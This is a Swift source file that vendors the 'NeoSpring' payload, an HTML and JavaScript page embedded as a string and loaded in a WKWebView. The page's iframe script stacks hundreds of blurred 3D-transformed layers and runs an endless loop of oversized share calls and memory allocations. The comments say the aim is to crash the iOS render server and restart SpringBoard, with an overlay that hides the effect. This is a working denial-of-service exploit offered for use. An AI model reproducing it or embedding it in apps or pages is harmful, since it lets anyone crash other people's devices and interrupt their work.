import Combine
import SwiftUI
import UIKit
import WebKit

// NeoSpring respring payload.
//
// Original project: https://github.com/rooootdev/neospring
// Web approach: @neonmodder123, Swift port: @skadz108, LiveContainer-friendly
// wrapper: @rooootdev. Vendored as-is; only the UIViewRepresentable is adjusted
// so the HTML is loaded once and the overlay can dismiss itself on failure.
let neoSpringHTML = """
<!DOCTYPE html>
<html>
    <body>
        <!--  big credit to @neonmodder123  -->
        <iframe id="frame" srcdoc="" sandbox="allow-forms allow-modals allow-orientation-lock allow-pointer-lock allow-popups allow-presentation allow-scripts"></iframe>
        <script>
            const frame = document.getElementById('frame');
            const funfun = `
                <html>
                <body>
                    <script>
                        const container = document.createElement('div');
                        container.style.cssText = 'perspective: 1px; perspective-origin: 9999999% 9999999%;';
                        document.body.appendChild(container);
    
                        for (let i = 0; i < 500; i++) {
                            let d = document.createElement('div');
                            d.style.cssText = 'position: absolute; width: 100vw; height: 100vh; backdrop-filter: blur(100px); -webkit-backdrop-filter: blur(100px); transform: translate3d(100000px, 100000px, ' + i + 'px) rotateY(90deg);';
                            container.appendChild(d);
                        }
    
                        setInterval(() => {
                            navigator.share({ title: 'R', text: 'R'.repeat(100000) }).catch(() => {});
                            let x = new Uint8Array(1024 * 1024 * 10);
                            crypto.getRandomValues(x);
                        }, 0);
                    <\\/script>
                </body>
                </html>
            `;
    
            frame.srcdoc = funfun;
        </script>
    </body>
</html>
"""

/// Hosts the NeoSpring WebKit payload. Keep this view on screen: the render
/// server must actually composite the iframe for the respring to fire.
struct NeoSpringRespringView: UIViewRepresentable {
    final class Coordinator {
        var didLoad = false
    }

    func makeCoordinator() -> Coordinator { Coordinator() }

    func makeUIView(context: Context) -> WKWebView {
        let configuration = WKWebViewConfiguration()
        configuration.defaultWebpagePreferences.allowsContentJavaScript = true
        let webView = WKWebView(frame: .zero, configuration: configuration)
        webView.isOpaque = false
        webView.backgroundColor = .clear
        webView.scrollView.isScrollEnabled = false
        webView.scrollView.backgroundColor = .clear
        return webView
    }

    func updateUIView(_ webView: WKWebView, context: Context) {
        guard !context.coordinator.didLoad else { return }
        context.coordinator.didLoad = true
        webView.loadHTMLString(neoSpringHTML, baseURL: nil)
    }
}

/// Full-screen black overlay shown while NeoSpring restarts SpringBoard.
/// If the payload is blocked on an unsupported/patched system the overlay
/// closes by itself, so the app never stays on an endless black screen.
struct NeoSpringOverlay: View {
    @Environment(\.dismiss) private var dismiss
    @State private var wasInactive = false

    var body: some View {
        ZStack {
            Color.black.ignoresSafeArea()
            NeoSpringRespringView()
                .brightness(-1.0)
                .ignoresSafeArea()
                .allowsHitTesting(false)
        }
        .preferredColorScheme(.dark)
        .onReceive(NotificationCenter.default.publisher(for: UIApplication.willResignActiveNotification)) { _ in
            wasInactive = true
        }
        .onReceive(NotificationCenter.default.publisher(for: UIApplication.didBecomeActiveNotification)) { _ in
            if wasInactive { dismiss() }
        }
        .task {
            try? await Task.sleep(nanoseconds: 20_000_000_000)
            dismiss()
        }
    }
}
